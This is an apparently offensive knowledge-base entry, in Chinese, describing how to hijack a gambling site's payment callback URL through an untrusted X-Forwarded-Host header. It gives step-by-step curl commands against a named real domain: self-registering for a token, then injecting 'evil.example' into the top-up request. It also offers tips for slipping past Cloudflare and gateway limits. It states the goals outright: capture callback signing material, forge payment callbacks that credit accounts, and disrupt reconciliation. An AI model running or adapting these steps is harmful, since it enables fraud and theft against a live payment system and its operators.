## 漏洞：充值下单接口信任 X-Forwarded-Host，服务端回调地址 BackURI 可被劫持

### 原理
站点生成第三方支付会话时，用请求头 `X-Forwarded-Host` 拼站点自身域名，构造
`https://<host>/pay/callback/<payment_id>` 作为 BackURI 交给网关。未做 Host 白名单、未做
「取配置里的 site_domain」兜底。于是攻击者用一个自定义头即可决定网关回调落到哪个域。

### 前置条件
- 任意会员 JWT：`POST /api/member/register` 自助注册即可（注册不校验验证码，见 kb:gambling-zhanqun-member-register-no-captcha-jwt-bootstrap-zg）。
- 无需真实资金，下单即产生收银台会话。
- 出网可达站点与支付网关（本例 Cloudflare 前置，用 `curl --noproxy '*'` 直连，带浏览器 UA；python requests 易被 CF TLS 指纹拦）。

### 复现步骤
```bash
BASE=https://<站点域名>
# 0) 自注册拿 JWT
JWT=$(curl -s --noproxy '*' -A "$UA" -X POST "$BASE/api/member/register" \
  -H 'Content-Type: application/json' \
  -d '{"name":"t'"$RANDOM"'","phone":"0'"$RANDOM"'0001","password":"<REDACTED>!a1","password_confirmation":"<REDACTED>!a1","qk_pwd":"123456","register_site":"'"$BASE"'","is_mobile":1,"lang":"th","currency":"THB","dial_code":"66"}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')

# 1) 带 XFH 下单（A 组：攻击者域）
PAY_URL=$(curl -s --noproxy '*' -A "$UA" -X POST "$BASE/api/recharge/online" \
  -H "Authorization: Bearer $JWT" -H 'Content-Type: application/json' \
  -H 'X-Forwarded-Host: evil.example' \
  -d '{"money":100,"payment_type":"online_usdt","payment_id":28}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["pay_url"])')

# 2) 打开收银台，读 BackURI
curl -s --noproxy '*' -A "$UA" "$PAY_URL" | grep -oE "<input[^>]*name='BackURI'[^>]*>"

# 3) 对照组：同参去掉 XFH（B 组），应回落站点自身域名
curl -s --noproxy '*' -A "$UA" -X POST "$BASE/api/recharge/online" \
  -H "Authorization: Bearer $JWT" -H 'Content-Type: application/json' \
  -d '{"money":100,"payment_type":"online_usdt","payment_id":28}' \
  | python3 -c 'import sys,json;print(json.load(sys.stdin)["pay_url"])'
# 取该 pay_url 再 grep BackURI → 期望 https://<站点域名>/pay/callback/28

# 4) 端口保留验证（可选）：-H 'X-Forwarded-Host: evil.example:8443'
#    → BackURI 变成 https://evil.example:8443/pay/callback/28
```

真实报文样例（收银台隐藏域）：
```
value='https://evil.example/pay/callback/28' name='BackURI'
value='https://zgame777.top/wap/index.html'  name='FrontURI'   # 不随 XFH 变
```
同单报文里还带 `Merchant / Reference / Amount / Customer / Key(32hex 每单独立)`，
也就是完整回调验签要素；回调一旦发到攻击者域，这些字段与签名算法所需素材一并到手。

### 判据
- 成立：带 XFH 的单，收银台 BackURI 主机等于所给值（端口保留）；去掉 XFH 回落站点自身域。
- 必须做单变量对照，避免把「网关随机/缓存」误判成注入。
- 辅证：其它用站点域拼 URL 的接口（如 `GET /api/wheel/setting` 的 `pic`）同时被替换成 `https://evil.example/...`。

### 失败常见原因
- 收银台仍显示站点域名：该版本从配置读 site_domain，不信任头；换 `X-Forwarded-Proto`/`Host`/`Forwarded` 再试。
- 拿到 pay_url 但收银台 403/超时：网关按出口 IP/Referer 限制，换干净出口、带 UA、降并发（间隔 ≥2s）。
- 回调没真正到攻击者域：BackURI 需公网可达（HTTPS 最佳），网关会做可达性校验；本地/私网地址可能被改回默认值。
- 下单 400：payment_id 不在放行名单，需先枚举通道（见 kb:zgame777-hidden-payment-channel-enum-help2pay-cashier-leak-b）。

### 影响与后续
- 截获真实回调报文 + 每单 Key → 为逆向网关验签、伪造回调入账供料。
- 回调地址全局无白名单：可让某单回调永久丢到死域，制造人工对账混乱（真实付款但系统不入账）。
- 注意 FrontURI 是浏览器跳转页、不受污染，不要看错字段。